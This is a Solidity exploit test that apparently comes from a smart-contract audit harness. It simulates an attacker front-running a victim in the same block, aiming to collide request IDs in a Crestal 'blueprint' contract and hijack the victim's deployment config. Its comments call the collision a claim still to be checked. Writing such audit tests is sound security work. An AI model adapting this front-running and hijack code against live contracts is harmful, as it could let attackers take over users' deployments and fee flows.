// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9013_L11_r1 is ExhibitHarness {
    address victim;
    address attacker = makeAddr("minerAttacker");
    string prop = "proposalBlob";
    string url = "https://app.crestal.network";

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        // L11 boundary: zero costs for CREATE_AGENT_OP and UPDATE_AGENT_OP (defaults are 0)
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _victimCreate(bytes32 pid) internal returns (bytes32 req) {
        vm.prank(victim);
        req = blueprint.createAgentWithToken(pid, prop, workerAddress, url, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        victim = vm.addr(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid1 = keccak256("victim-project-1");
        bytes32 pid2 = keccak256("victim-project-2");

        // Miner includes both txs in the SAME block (same timestamp): victim's
        // createAgentWithToken and the attacker's front-run with identical calldata inputs.
        vm.warp(block.timestamp + 1);

        // Victim's in-flight tx lands (Status.Pickup, private worker, zero cost)
        bytes32 victimReq = _victimCreate(pid1);

        // Attacker front-runs/lands in the same block with the same observable inputs,
        // trying to produce a colliding requestID and claim deploymentOwners[requestID]
        vm.prank(attacker);
        bytes32 attackerReq = blueprint.createProjectIDAndDeploymentRequest(pid2, prop, url);

        // Claim: timestamp grinding lets the attacker land the SAME requestID first.
        // If true, attacker now owns the shared request ID and can redirect the victim's
        // deployment config / fee flow at zero cost.
        assertTrue(attackerReq == victimReq, "no requestID collision: hijack impossible");

        // Claim: attacker (as recorded owner) can update the victim's deployment config
        bool ok = _bypass(
            "attackerUpdatesVictimDeployment",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.updateWorkerDeploymentConfig,
                (address(mockToken), pid1, victimReq, "hijacked-config")
            )
        );
        assertTrue(ok, "attacker could not update victim deployment config");
    }
}
```